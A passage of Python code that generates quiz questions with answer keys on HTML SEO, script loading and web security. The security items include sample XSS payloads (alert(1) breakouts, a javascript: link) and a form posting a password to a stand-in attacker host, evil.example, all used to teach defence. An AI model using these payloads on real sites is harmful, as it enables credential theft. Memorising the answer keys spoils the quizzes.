             "Honest, descriptive metadata.", df(idx, i + 3))
    # -- mc facts 2
    b.facts(L, "mc-seo-facts", [
        ("Search snippet comes from…",
         "meta description or page content chosen by search engine",
         ["keywords meta", "title only", "alt text only"]),
        ("Canonical is a…",
         "strong hint, not absolute directive; redirects stronger",
         ["redirect", "guarantee", "robots rule"]),
        ("Robots.txt controls…",
         "crawling access, not indexing directly",
         ["indexing guarantee", "user access",
          "ranking"]),
        ("Heading hierarchy for SEO/accessibility…",
         "logical outline with descriptive headings",
         ["keyword stuffing", "h1 per paragraph",
          "headings for font size"]),
        ("Page speed/Core Web Vitals…",
         "user experience signals among ranking factors",
         ["only ranking factor", "irrelevant",
          "meta tag"]),
        ("Duplicate content handling…",
         "canonical, redirects, internal link consistency",
         ["keywords meta", "hidden text",
          "cloaking"]),
        ("Structured data must…",
         "match visible page content accurately",
         ["contain hidden offers", "replace content",
          "include keywords"]),
        ("URL structure guidance…",
         "readable, descriptive, stable URLs",
         ["session IDs in URLs", "keyword stuffing",
          "changing URLs often"]),
    ])
    # -- scenarios
    b.scenarios(L, "mc-scenarios", [
        ("Shared links show wrong image/title. Check…",
         "Open Graph tags with absolute URLs; clear platform cache",
         ["Keywords meta", "Favicon", "Alt text"]),
        ("Duplicate product pages indexed with parameters. Fix?",
         "Canonical to clean URL plus consistent internal links",
         ["Noindex product pages", "Meta refresh",
          "Hide parameters with CSS"]),
        ("Search result titles rewritten by Google. Improve…",
         "Concise descriptive title matching page content/H1",
         ["Keyword stuff title", "Duplicate titles",
          "Empty title"]),
        ("Staging site appears in search. Fix properly?",
         "Block access (auth) and noindex; remove from index via search console",
         ["Robots.txt only", "Canonical only",
          "Keywords meta"]),
        ("Rich results not showing despite JSON-LD. Check…",
         "Validity, required properties, content match, eligibility guidelines",
         ["Add keywords meta", "Hide structured data",
          "Duplicate JSON-LD"]),
        ("Multilingual pages competing in search. Add…",
         "hreflang annotations and self-referencing canonicals",
         ["Canonical all to one language",
          "Noindex translations", "Meta refresh by IP"]),
        ("Image traffic low, alt empty on product photos. Fix?",
         "Descriptive alt text and context",
         ["Keyword stuff alt", "Title attributes only",
          "File name only"]),
    ])
    # -- tf
    b.truths(L, "tf-seo", [
        ("Each page should have a unique descriptive title.", True,
         "Titles in results/tabs.", "Unique titles.", 2),
        ("Meta keywords drives modern rankings.", False,
         "Ignored by major engines.", "Obsolete keywords.", 2),
        ("Canonical declares preferred duplicate URL.", True,
         "Duplicate handling hint.", "Canonical hint.", 2),
        ("og:image sets social preview image.", True,
         "Open Graph image.", "Share image.", 2),
        ("Robots.txt guarantees pages won't be indexed.", False,
         "Controls crawling; known URLs can index without content.",
         "Crawl versus index.", 3),
        ("Structured data must match visible content.", True,
         "Guideline compliance.", "Honest data.", 2),
        ("Descriptive anchor text helps users and SEO.", True,
         "Destination context.", "Anchor text.", 2),
        ("Meta description guarantees exact snippet.", False,
         "Search engine may choose other text.", "Snippet choice.", 3),
    ])
    # -- bug
    bugs = [
        ("<meta name=\"description\" content=\"Shoes\"> /* same on all pages */",
         "Write unique descriptive descriptions per page",
         ["Add keywords meta", "Quote Shoes", "Remove description as improvement"],
         "Duplicate descriptions.", "Unique metadata."),
        ("<link rel=\"canonical\" href=\"https://other-site.com/shoes\"> /* accidental */",
         "Canonical must point to own preferred URL",
         ["Canonical to competitor is fine", "Quote URL",
          "Remove title"],
         "Wrong canonical domain.", "Own preferred URL."),
        ("<meta property=\"og:image\" content=\"/shoe.jpg\">",
         "Use absolute URL for og:image",
         ["Relative is reliable everywhere", "Quote path",
          "Add alt"],
         "Relative OG image.", "Absolute share URL."),
        ("<title>Home</title> /* product page */",
         "Descriptive unique title for the page",
         ["Add keywords title", "Quote Home",
          "Remove title"],
         "Generic title.", "Descriptive title."),
        ("<meta name=\"robots\" content=\"noindex\"> /* production homepage by accident */",
         "Remove noindex from pages that should be indexed",
         ["Add nofollow", "Quote noindex", "Add canonical"],
         "Accidental noindex.", "Indexable production."),
        ("<head><title>Shoes | Shop</title><meta name=\"description\" content=\"Comfortable running shoes.\"></head>",
         "Nothing is wrong; title plus description",
         ["Description invalid", "Title must match H1 exactly",
          "Meta needs property"],
         "Valid metadata.", "Verify before fixing."),
        ("<script type=\"application/ld+json\">{\"@type\":\"Product\",\"price\":\"1\"}</script> /* visible price is 100 */",
         "Structured data must match visible content",
         ["Hidden price is strategy", "Quote price",
          "Remove title"],
         "Misleading structured data.", "Honest data."),
        ("<a href=\"/shoes\">click here</a>",
         "Use descriptive anchor text: 'Running shoes'",
         ["Add title attribute as complete fix", "Quote text",
          "Remove href"],
         "Uninformative anchor.", "Descriptive link."),
    ]
    for i, (code, correct, wrong, expl, hint) in enumerate(bugs):
        b.bug(L, "bug-fix", "What is the fix for this HTML?", code,
              correct, wrong, expl, hint, df(idx, i + 5))


def lesson14(b, L):
    idx = 13
    # -- output: script execution order
    for i in range(9):
        cases = [
            ("<script src=\"a.js\"></script>\n<script src=\"b.js\"></script>",
             "a.js executes before b.js; parsing blocked at each",
             ["b.js first", "Parallel execution guaranteed",
              "After DOMContentLoaded"]),
            ("<script defer src=\"a.js\"></script>\n"
             "<script defer src=\"b.js\"></script>\n<p>Content</p>",
             "a.js then b.js after parsing, before DOMContentLoaded",
             ["b.js then a.js", "During parsing in head order blocking",
              "After window load"]),
            ("<script async src=\"a.js\"></script>\n"
             "<script async src=\"b.js\"></script>",
             "Whichever downloads first executes first; order not guaranteed",
             ["a.js always first", "After parsing in order",
              "Before parsing"]),
            ("<script type=\"module\" src=\"app.js\"></script>",
             "Deferred by default; executes after parsing",
             ["Blocks parsing", "Async unordered",
              "Never executes"]),
            ("<p>Before</p>\n<script src=\"a.js\"></script>\n<p>After</p>",
             "Parser reaches script, blocks, executes a.js, then parses After",
             ["After parsed first", "Script deferred",
              "Script ignored"]),
        ]
        code, correct, wrong = cases[i % len(cases)]
        b.output(L, "out-script-order", code, correct, D(correct, wrong),
                 "Classic scripts block parsing in order; defer preserves "
                 "order after parsing; async executes on download; modules "
                 "defer by default.",
                 "Classic/defer/async/module timing.", df(idx, i),
                 text="What is the execution behavior?")
    # -- output: resource hints
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = ("<link rel=\"preload\" href=\"hero.jpg\" as=\"image\" "
                    "fetchpriority=\"high\">")
            correct, wrong = ("Preload critical hero image early with high priority",
                              ["Prefetch for next page", "Stylesheet",
                               "Canonical"])
            expl = "preload for current-page critical resources."
        elif variant == 1:
            code = ("<link rel=\"preconnect\" "
                    "href=\"https://fonts.googleapis.com\">")
            correct, wrong = ("Warm up connection (DNS/TCP/TLS) to font origin",
                              ["Download font file", "Prefetch page",
                               "DNS only"])
            expl = "preconnect connection warmup."
        elif variant == 2:
            code = ("<link rel=\"prefetch\" href=\"/next-page.html\">")
            correct, wrong = ("Low-priority fetch for likely next navigation",
                              ["Critical current resource",
                               "Render-blocking", "Preload image"])
            expl = "prefetch for future navigation."
        else:
            code = ("<link rel=\"stylesheet\" href=\"styles.css\">")
            correct, wrong = ("Render-blocking CSS in head (needed for first paint styling)",
                              ["Non-blocking by default", "Deferred script",
                               "Prefetch"])
            expl = "CSS blocks rendering until loaded."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-resource-hints", code, correct,
                 D(correct, wrong), expl, "Resource hint purposes.",
                 df(idx, i + 2), text="What does this do?")
    # -- output: loading performance patterns
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = ("<script src=\"analytics.js\" async></script>")
            correct, wrong = ("Independent analytics loads without blocking parsing; order irrelevant",
                              ["Blocks parsing", "Deferred in order",
                               "Never loads"])
            expl = "async for independent scripts."
        elif variant == 1:
            code = ("<script defer src=\"app.js\"></script>\n"
                    "<script defer src=\"vendor.js\"></script> "
                    "/* app depends on vendor */")
            correct, wrong = ("Order preserved: app runs before vendor — dependency order wrong; swap tags",
                              ["Vendor first automatically",
                               "Async order", "Both after load"])
            expl = "defer preserves document order."
        elif variant == 2:
            code = ("<link rel=\"preload\" href=\"font.woff2\" as=\"font\" "
                    "type=\"font/woff2\" crossorigin>")
            correct, wrong = ("Preload critical font; crossorigin required for font preload matching",
                              ["Prefetch font", "Invalid crossorigin",
                               "Stylesheet preload"])
            expl = "Font preload needs crossorigin."
        else:
            code = ("<script src=\"huge.js\"></script>\n"
                    "<p>Important content</p> /* in head */")
            correct, wrong = ("Parser-blocking script delays content rendering",
                              ["Content renders first", "Deferred by default",
                               "Async by default"])
            expl = "Classic head script blocks."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-loading-patterns", code, correct,
                 D(correct, wrong), expl, "Loading behavior.",
                 df(idx, i + 4), text="What is the result?")
    # -- output: module/imports
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = ("<script type=\"module\">\n"
                    "  import { init } from './app.js';\n"
                    "  init();\n</script>")
            correct, wrong = ("ES module inline script, deferred, strict mode",
                              ["Classic blocking script", "Invalid import",
                               "JSON data"])
            expl = "Module scripts."
        elif variant == 1:
            code = ("<link rel=\"modulepreload\" href=\"./app.js\">")
            correct, wrong = ("Preload module and its dependency graph",
                              ["Prefetch page", "Stylesheet preload",
                               "DNS hint"])
            expl = "modulepreload for module graphs."
        elif variant == 2:
            code = ("<script nomodule src=\"legacy.js\"></script>\n"
                    "<script type=\"module\" src=\"modern.js\"></script>")
            correct, wrong = ("Modern browsers run module, skip nomodule; old browsers reverse",
                              ["Both run everywhere", "Neither runs",
                               "Invalid attributes"])
            expl = "Differential serving pattern."
        else:
            code = ("<link rel=\"dns-prefetch\" "
                    "href=\"https://cdn.example.com\">")
            correct, wrong = ("Resolve DNS early for third-party origin",
                              ["Full connection warmup", "Download asset",
                               "Prefetch page"])
            expl = "dns-prefetch is lighter than preconnect."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-modules", code, correct, D(correct, wrong),
                 expl, "Module loading.", df(idx, i + 1),
                 text="What happens?")
    # -- mc: loading facts
    rows = [
        ("defer", "download parallel, execute after parsing in order",
         ["execute on download unordered", "block parsing",
          "after window load"]),
        ("async", "download parallel, execute as soon as ready",
         ["ordered after parsing", "block parsing",
          "never execute"]),
        ("preload", "fetch critical current-page resource early",
         ["future page fetch", "connection warmup",
          "DNS only"]),
        ("prefetch", "low-priority fetch for future navigation",
         ["critical resource", "render blocking",
          "connection warmup"]),
        ("preconnect", "warm DNS/TCP/TLS to an origin",
         ["download resource", "DNS only",
          "cache page"]),
        ("modulepreload", "preload JS module graph",
         ["CSS preload", "page prefetch",
          "font preload"]),
        ("render-blocking CSS", "browser delays first paint until CSS loads",
         ["CSS never blocks", "CSS deferred always",
          "inline only"]),
        ("DOMContentLoaded", "fires after HTML parsed and deferred scripts run",
         ["after all images", "before parsing",
          "on window load only"]),
    ]
    for i, (term, correct, wrong) in enumerate(rows):
        b.mc(L, "mc-loading-facts", f"{term} means…", correct, wrong,
             f"{term}: {correct}.", "Loading vocabulary.", df(idx, i))
    # -- mc pick
    goals = [
        ("app script depending on DOM",
         "defer (or module) script in head",
         ["Classic blocking head script", "async with DOM dependency timing risk",
          "Inline script before content"]),
        ("independent analytics",
         "async script",
         ["defer ordered", "Classic blocking",
          "preload only"]),
        ("critical hero image discovered in CSS",
         "preload as=image fetchpriority=high (or use img)",
         ["prefetch", "dns-prefetch", "lazy load"]),
        ("third-party font origin",
         "preconnect to font origins",
         ["prefetch font CSS as connection",
          "preload origin", "canonical"]),
        ("likely next page",
         "prefetch (or prerender speculation rules where supported)",
         ["preload next page as critical", "preconnect page",
          "modulepreload page"]),
        ("critical font file",
         "preload as=font crossorigin with font-display swap",
         ["prefetch font", "dns-prefetch font file",
          "async font"]),
        ("ordered vendor + app scripts",
         "defer in dependency order, or modules with imports",
         ["async both", "Classic at end as only option",
          "preload only"]),
        ("below-fold images",
         "loading=lazy, no preload",
         ["preload all images", "fetchpriority high all",
          "prefetch images"]),
    ]
    for i, (goal, correct, wrong) in enumerate(goals):
        b.mc(L, "mc-pick-loading", f"Best loading strategy for {goal}?",
             correct, wrong, f"The strategy: {correct}.",
             "Prioritize critical resources.", df(idx, i + 3))
    # -- mc facts 2
    b.facts(L, "mc-perf-facts", [
        ("Too many preloads…",
         "compete for bandwidth and can hurt performance; preload only critical",
         ["always help", "free", "block rendering"]),
        ("Unused preload warning means…",
         "preloaded resource not used soon; wrong as/type or unnecessary",
         ["faster page", "cache hit", "invalid HTML"]),
        ("Critical CSS inlining…",
         "inline above-fold CSS, defer rest carefully",
         ["inline all CSS always", "no CSS in head",
          "async CSS default"]),
        ("Script at end of body versus defer…",
         "defer in head downloads earlier in parallel; both avoid blocking content above",
         ["identical timing", "end body downloads earlier",
          "defer blocks"]),
        ("Third-party scripts risk…",
         "performance, privacy, security; load async/lazy, audit regularly",
         ["no risk", "always cached", "render faster"]),
        ("HTTP caching headers…",
         "let repeat visits reuse assets; fingerprint filenames for immutable caching",
         ["HTML meta only", "preload replaces cache",
          "no effect"]),
        ("Compression (gzip/brotli)…",
         "reduces transfer size of text assets",
         ["image format", "caching", "minification only"]),
        ("Minification…",
         "removes whitespace/comments reducing size",
         ["compresses images", "caches assets",
          "defers scripts"]),
    ])
    # -- scenarios
    b.scenarios(L, "mc-scenarios", [
        ("Head classic script delays first paint. Fix?",
         "defer/module/async as appropriate, or move and bundle",
         ["Add more head scripts", "preload script only as unblock",
          "Inline huge script"]),
        ("Preloaded font downloads twice. Check…",
         "crossorigin and type/as matching the actual font request",
         ["Alt text", "Canonical", "Decoding"]),
        ("Analytics blocks rendering. Load it…",
         "async (or lazy after interaction/consent)",
         ["Classic head", "defer ordered before app",
          "preload"]),
        ("LCP image in CSS background discovered late. Improve?",
         "preload it or use img element with fetchpriority",
         ["prefetch it", "lazy load", "dns-prefetch image"]),
        ("Many preconnects to unused origins. Guidance?",
         "Preconnect only to critical origins actually used",
         ["Preconnect everywhere", "Remove all hints",
          "Prefetch origins"]),
        ("Deferred scripts run in wrong dependency order. Fix?",
         "Reorder tags (defer preserves order) or use module imports",
         ["Add async", "Preload both",
          "Move to body end unordered"]),
        ("Next-page navigation slow, prediction confident. Use…",
         "prefetch/prerender speculation for likely navigation",
         ["preload next page critical", "preconnect only",
          "Cache HTML forever"]),
    ])
    # -- tf
    b.truths(L, "tf-loading", [
        ("defer scripts execute in order after parsing.", True,
         "Ordered deferred execution.", "Defer order.", 2),
        ("async scripts guarantee execution order.", False,
         "Download order decides.", "Async unordered.", 2),
        ("Module scripts are deferred by default.", True,
         "Modules defer.", "Module timing.", 2),
        ("Classic head scripts block parsing.", True,
         "Parser-blocking.", "Blocking scripts.", 2),
        ("preload is for critical current-page resources.", True,
         "Early fetch priority.", "Preload critical.", 2),
        ("prefetch is low priority for future navigation.", True,
         "Future fetch.", "Prefetch future.", 2),
        ("CSS in head is render-blocking.", True,
         "First paint waits for CSS.", "CSS blocks render.", 3),
        ("More preloads always improve performance.", False,
         "Bandwidth competition.", "Preload sparingly.", 3),
    ])
    # -- bug
    bugs = [
        ("<script src=\"app.js\"></script> /* in head, blocks rendering */",
         "Add defer (or type=module) if script needs DOM",
         ["Add async if order/DOM timing matters as complete fix",
          "Quote app.js", "Move title"],
         "Parser-blocking script.", "Defer app script."),
        ("<link rel=\"preload\" href=\"font.woff2\" as=\"font\"> /* downloads twice */",
         "Add crossorigin (and type) to match font request",
         ["Remove preload as only fix", "Quote font",
          "Add async"],
         "Font preload mismatch.", "Crossorigin font."),
        ("<script async src=\"vendor.js\"></script><script async src=\"app.js\"></script> /* app needs vendor */",
         "Use defer in order or module imports for dependencies",
         ["Async preserves order", "Preload both as order fix",
          "Quote src"],
         "Async dependency race.", "Ordered defer."),
        ("<link rel=\"prefetch\" href=\"hero.jpg\"> /* current page hero */",
         "Use preload as=image for critical current-page hero",
         ["Prefetch is higher priority", "Add decoding",
          "Quote hero"],
         "Wrong hint priority.", "Preload hero."),
        ("<link rel=\"preload\" href=\"styles.css\" as=\"script\">",
         "as must match resource type: as=\"style\"",
         ["Quote styles", "Add async", "Remove href"],
         "Wrong as type.", "Match as type."),
        ("<script defer src=\"app.js\"></script>",
         "Nothing is wrong; deferred app script",
         ["defer invalid in head", "Script must be at body end",
          "defer blocks parsing"],
         "Valid defer.", "Verify before fixing."),
        ("<link rel=\"preconnect\" href=\"https://unused.example.com\"> /* many unused */",
         "Remove unused preconnects; keep only critical origins",
         ["Add more preconnects", "Quote URL",
          "Prefetch origin"],
         "Wasted connections.", "Critical origins only."),
        ("<img src=\"below.jpg\" alt=\"Below\" fetchpriority=\"high\" loading=\"lazy\">",
         "Remove high priority/lazy conflict; lazy below-fold needs no high priority",
         ["Preload it", "Quote Below", "Add decoding as fix"],
         "Conflicting hints.", "Consistent priority."),
    ]
    for i, (code, correct, wrong, expl, hint) in enumerate(bugs):
        b.bug(L, "bug-fix", "What is the fix for this HTML?", code,
              correct, wrong, expl, hint, df(idx, i + 5))


def lesson15(b, L):
    idx = 14
    # -- output: XSS contexts
    for i in range(9):
        variant = i % 4
        if variant == 0:
            code = ("element.textContent = userInput;")
            correct, wrong = ("Safe: inserted as text, markup not parsed",
                              ["XSS vulnerability", "HTML parsed",
                               "Invalid API"])
            expl = "textContent escapes by construction."
        elif variant == 1:
            code = ("element.innerHTML = userInput;")
            correct, wrong = ("XSS risk: user markup/script handlers parsed",
                              ["Safe text insertion", "Escaped automatically",
                               "Invalid API"])
            expl = "innerHTML with untrusted input is XSS."
        elif variant == 2:
            code = ("<p>Hello &lt;script&gt;alert(1)&lt;/script&gt;</p>")
            correct, wrong = ("Escaped text displays literally, no script execution",
                              ["Script executes", "Invalid entities",
                               "Hidden text"])
            expl = "Entity escaping in HTML context."
        else:
            code = ("<a href=\"javascript:alert(1)\">Click</a>")
            correct, wrong = ("javascript: URL executes script on click; block user-supplied schemes",
                              ["Safe link", "Invalid href ignored always",
                               "Download link"])
            expl = "URL context needs scheme allowlist."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-xss-contexts", code, correct, D(correct, wrong),
                 expl, "Escaping by context.", df(idx, i),
                 text="What is the security result?")
    # -- output: sandbox/referrer/noopener
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = ("<iframe src=\"https://untrusted.example\" "
                    "sandbox=\"allow-scripts\"></iframe>")
            correct, wrong = ("Scripts allowed but same-origin access, forms, popups restricted by sandbox",
                              ["Full access", "Scripts blocked",
                               "Invalid sandbox"])
            expl = "Sandbox restrictions, allow-scripts only."
        elif variant == 1:
            code = ("<iframe src=\"https://untrusted.example\" "
                    "sandbox></iframe>")
            correct, wrong = ("Maximum restrictions: no scripts, forms, same-origin, popups",
                              ["Full access", "Only scripts blocked",
                               "Invalid empty sandbox"])
            expl = "Empty sandbox is most restrictive."
        elif variant == 2:
            code = ("<a href=\"https://external.example\" target=\"_blank\" "
                    "rel=\"noopener noreferrer\">External</a>")
            correct, wrong = ("New tab cannot access opener; no referrer sent",
                              ["Opener access retained", "Referrer full URL",
                               "Invalid rel"])
            expl = "noopener/noreferrer protection."
        else:
            code = ("<img src=\"https://cdn.example/x.jpg\" "
                    "referrerpolicy=\"no-referrer\" alt=\"X\">")
            correct, wrong = ("No Referer header sent with image request",
                              ["Full URL referrer", "Invalid policy",
                               "Image blocked"])
            expl = "referrerpolicy controls Referer."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-sandbox-referrer", code, correct,
                 D(correct, wrong), expl, "Embedding protections.",
                 df(idx, i + 2), text="What protection applies?")
    # -- output: SRI/CSP
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = ("<script src=\"https://cdn.example/lib.js\" "
                    "integrity=\"sha384-abc...\" "
                    "crossorigin=\"anonymous\"></script>")
            correct, wrong = ("SRI: browser verifies hash, blocks tampered script",
                              ["Encryption", "Caching hint",
                               "Invalid integrity"])
            expl = "Subresource Integrity."
        elif variant == 1:
            code = ("Content-Security-Policy: default-src 'self'; "
                    "script-src 'self'")
            correct, wrong = ("CSP restricts resources/scripts to same origin",
                              ["CORS policy", "Cookie policy",
                               "Cache policy"])
            expl = "CSP allowlist."
        elif variant == 2:
            code = ("<meta http-equiv=\"Content-Security-Policy\" "
                    "content=\"default-src 'self'\">")
            correct, wrong = ("CSP delivered via meta (header preferred, some directives unsupported in meta)",
                              ["Full header equivalent", "Invalid meta",
                               "SEO tag"])
            expl = "Meta CSP limitations."
        else:
            code = ("<form action=\"https://evil.example/collect\" "
                    "method=\"post\">"
                    "<input name=\"password\" type=\"password\"></form>")
            correct, wrong = ("Credentials posted to external origin; form action hijacking risk",
                              ["Safe form", "Invalid action",
                               "Password encrypted"])
            expl = "Form action destination matters."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-sri-csp", code, correct, D(correct, wrong),
                 expl, "Integrity and policy.", df(idx, i + 4),
                 text="What does this do?")
    # -- output: attribute/URL escaping
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = ("<div title=\"&quot; onmouseover=&quot;alert(1)\">"
                    "Hover</div>")
            correct, wrong = ("Quotes escaped inside attribute; no handler injection",
                              ["Handler injected", "Invalid title",
                               "Script executes"])
            expl = "Attribute context escaping."
        elif variant == 1:
            code = ("<a href=\"/search?q=%3Cscript%3E\">Search</a>")
            correct, wrong = ("URL-encoded query value; markup not parsed as HTML",
                              ["Script executes", "Invalid encoding",
                               "Download"])
            expl = "URL encoding context."
        elif variant == 2:
            code = ("const name = \"</script><script>alert(1)</script>\"; "
                    "/* embedded in inline script from user data */")
            correct, wrong = ("Breaks out of script block; JSON embedding must escape </script>",
                              ["Safe string", "Invalid JS only",
                               "Comment"])
            expl = "Script context breakout."
        else:
            code = ("<input value=\"user &amp; co\">")
            correct, wrong = ("Ampersand escaped in attribute value",
                              ["Entity invalid", "Value truncated",
                               "Script risk"])
            expl = "Attribute entity escaping."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-escaping", code, correct, D(correct, wrong),
                 expl, "Contextual escaping.", df(idx, i + 1),
                 text="What is the security result?")
    # -- mc: security facts
    rows = [
        ("XSS", "attacker script executes in victim page context",
         ["SQL injection", "CSRF only", "clickjacking"]),
        ("textContent assignment", "safe text insertion without HTML parsing",
         ["HTML parsing", "script execution", "attribute setting"]),
        ("iframe sandbox", "restricts embedded page capabilities",
         ["styles iframe", "lazy loads iframe",
          "same-origin grant"]),
        ("rel=noopener", "prevents new tab accessing window.opener",
         ["blocks navigation", "hides referrer only",
          "downloads file"]),
        ("referrerpolicy", "controls Referer header sent",
         ["controls cookies", "blocks requests",
          "sets canonical"]),
        ("SRI integrity", "hash verification of subresource",
         ["encryption", "compression", "caching"]),
        ("CSP", "allowlist policy for resource loading/execution",
         ["CORS", "cookie flags", "TLS"]),
        ("Trusted Types", "enforce safe DOM sink assignment policies",
         ["type checking", "HTTPS only", "input validation"]),
    ]
    for i, (term, correct, wrong) in enumerate(rows):
        b.mc(L, "mc-security-facts", f"{term} means…", correct, wrong,
             f"{term}: {correct}.", "Security vocabulary.", df(idx, i))
    # -- mc pick
    goals = [
        ("displaying user comment text",
         "textContent or framework auto-escaping",
         ["innerHTML with raw input", "document.write",
          "eval"]),
        ("rich text from users",
         "Sanitize with allowlist sanitizer (e.g. DOMPurify) plus CSP",
         ["innerHTML raw", "Strip script tags only with regex",
          "Escape everything and show markup"]),
        ("embedding untrusted widget",
         "iframe with sandbox restrictions and referrerpolicy",
         ["Direct script include", "innerHTML embed",
          "object element"]),
        ("external link new tab",
         "target=_blank rel=noopener noreferrer",
         ["target=_blank alone as best practice",
          "javascript: window.open", "form target"]),
        ("CDN script integrity",
         "SRI integrity hash + crossorigin",
         ["Trust CDN blindly", "Inline copy without updates as always best",
          "HTTP CDN"]),
        ("preventing inline script injection impact",
         "CSP without unsafe-inline, nonces/hashes for allowed scripts",
         ["CSP unsafe-inline everywhere", "Hide scripts",
          "Obfuscation"]),
        ("user-supplied URL in href",
         "Allowlist http/https/mailto schemes, encode properly",
         ["Allow javascript: URLs", "innerHTML link",
          "No validation"]),
        ("password field security basics",
         "HTTPS form, autocomplete=current-password, password manager friendly",
         ["HTTP form", "autocomplete off as security",
          "Show password by default"]),
    ]
    for i, (goal, correct, wrong) in enumerate(goals):
        b.mc(L, "mc-pick-security", f"Best approach for {goal}?",
             correct, wrong, f"The approach: {correct}.",
             "Defense in depth.", df(idx, i + 3))
    # -- mc facts 2
    b.facts(L, "mc-security-advanced", [
        ("Stored versus reflected XSS:",
         "stored persists in DB; reflected comes from request reflected in response",
         ["identical", "stored is client only",
          "reflected persists"]),
        ("Escaping must be…",
         "context-specific: HTML, attribute, URL, JS contexts differ",
         ["one escape fits all", "only quotes matter",
          "client-side only"]),
        ("allow-scripts + allow-same-origin together in sandbox…",
         "can let framed page remove its own sandbox; avoid combo for untrusted",
         ["safest combo", "required pair",
          "invalid combo"]),
        ("Clickjacking defense…",
         "frame-ancestors CSP / X-Frame-Options",
         ["sandbox own page", "noopener",
          "referrerpolicy"]),
        ("CSRF defense basics…",
         "SameSite cookies plus anti-CSRF tokens for state-changing forms",
         ["XSS escaping", "SRI", "CSP only"]),
        ("Mixed content…",
         "HTTPS page loading HTTP resources; blocked/upgraded by browsers",
         ["HTTP page with HTTPS", "image formats",
          "cookie issue"]),
        ("Autocomplete attributes and security…",
         "proper values help password managers; disabling hurts security usability",
         ["autocomplete off secures passwords",
          "invalid on password", "required off"]),
        ("DOM XSS sinks include…",
         "innerHTML, document.write, eval with untrusted data",
         ["textContent", "createElement",
          "setAttribute text"]),
    ])
    # -- scenarios
    b.scenarios(L, "mc-scenarios", [
        ("Comment system renders raw HTML from users. Fix?",
         "Escape on output / textContent; sanitize if rich text allowed",
         ["Strip word script", "Client-side filter only",
          "Hide comments"]),
        ("Third-party embed script compromised risk. Mitigate with…",
         "SRI where static, CSP restrictions, sandbox iframe embeds",
         ["Trust vendor", "Inline script",
          "Obfuscate"]),
        ("New-tab external links could tabnab. Add…",
         "rel=noopener noreferrer",
         ["target=_self", "download attribute",
          "referrerpolicy only as opener fix"]),
        ("Sensitive URL tokens leak via Referer to third parties. Set…",
         "referrerpolicy strict-origin-when-cross-origin or no-referrer",
         ["rel=canonical", "SRI", "sandbox"]),
        ("CSP breaks inline scripts. Proper migration…",
         "Move scripts external or use nonces/hashes; avoid unsafe-inline",
         ["Add unsafe-inline permanently",
          "Remove CSP", "Inline everything"]),
        ("User avatar URL allows javascript: scheme. Fix?",
         "Scheme allowlist validation for URLs",
         ["Escape quotes only", "innerHTML img",
          "Title attribute"]),
        ("Iframe widget needs scripts but not same-origin access. Sandbox?",
         "sandbox=\"allow-scripts\" without allow-same-origin",
         ["allow-scripts allow-same-origin",
          "No sandbox", "sandbox empty if scripts needed"]),
    ])
    # -- tf
    b.truths(L, "tf-security", [
        ("innerHTML with untrusted input risks XSS.", True,
         "Markup parsed.", "Unsafe sink.", 2),
        ("textContent inserts text safely.", True,
         "No HTML parsing.", "Safe sink.", 2),
        ("Empty sandbox attribute is most restrictive.", True,
         "All restrictions apply.", "Sandbox default.", 3),
        ("rel=noopener prevents opener access.", True,
         "Tabnabbing defense.", "Opener protection.", 2),
        ("SRI verifies subresource hash.", True,
         "Tamper detection.", "Integrity hash.", 2),
        ("Escaping is context-specific.", True,
         "HTML/attr/URL/JS differ.", "Contextual escaping.", 3),
        ("Regex stripping script tags sanitizes HTML safely.", False,
         "Bypassable; use sanitizer/escaping.", "No regex sanitizer.", 3),
        ("CSP can restrict script sources.", True,
         "Allowlist policy.", "Script sources.", 2),
    ])
    # -- bug
    bugs = [
        ("element.innerHTML = commentText;",
         "Use textContent or sanitize rich text with allowlist sanitizer",
         ["Strip script word", "Quote commentText",
          "Add CSP as only fix"],
         "XSS sink.", "Safe sink."),
        ("<a href=\"https://external.example\" target=\"_blank\">External</a>",
         "Add rel=\"noopener noreferrer\"",
         ["Remove target as only fix", "Quote External",
          "Add download"],
         "Opener/referrer exposure.", "Noopener."),
        ("<iframe src=\"https://untrusted.example\"></iframe>",
         "Add sandbox restrictions appropriate to embed",
         ["Add loading lazy as security", "Quote src",
          "Add title only"],
         "Unrestricted embed.", "Sandbox embed."),
        ("<script src=\"https://cdn.example/lib.js\"></script> /* no integrity */",
         "Add SRI integrity + crossorigin for static CDN script",
         ["Inline script copy blindly", "Quote src",
          "Add async as security"],
         "No integrity check.", "SRI hash."),
        ("<a href=\"javascript:alert(1)\">Click</a> /* user-supplied URL */",
         "Block javascript: scheme; allowlist URL schemes",
         ["Escape quotes only", "Add noopener as fix",
          "Quote Click"],
         "Dangerous URL scheme.", "Scheme allowlist."),
        ("<iframe src=\"https://widget.example\" sandbox=\"allow-scripts\" title=\"Widget\"></iframe>",
         "Nothing is wrong; sandboxed widget iframe with title",
         ["Sandbox invalid", "Title invalid",
          "Scripts must be blocked always"],
         "Valid sandboxed embed.", "Verify before fixing."),
        ("Content-Security-Policy: script-src 'unsafe-inline' *",
         "Restrict script-src to self/nonces; remove unsafe-inline and wildcard",
         ["Add unsafe-eval", "Quote policy",
          "Remove CSP"],
         "Permissive CSP.", "Strict CSP."),
        ("<form action=\"http://example.com/login\" method=\"post\"><input type=\"password\" name=\"p\"></form>",
         "Use HTTPS action for credential forms",
         ["Add autocomplete off as fix", "Quote login",
          "GET method"],
         "Credentials over HTTP.", "HTTPS form."),
    ]
    for i, (code, correct, wrong, expl, hint) in enumerate(bugs):
        b.bug(L, "bug-fix", "What is the fix for this HTML?", code,
              correct, wrong, expl, hint, df(idx, i + 5))


def lesson16(b, L):
    idx = 15
    # -- output: CLS reservation arithmetic
    for i in range(9):
        w, h = [(800, 600), (1200, 630), (400, 400), (1600, 900),
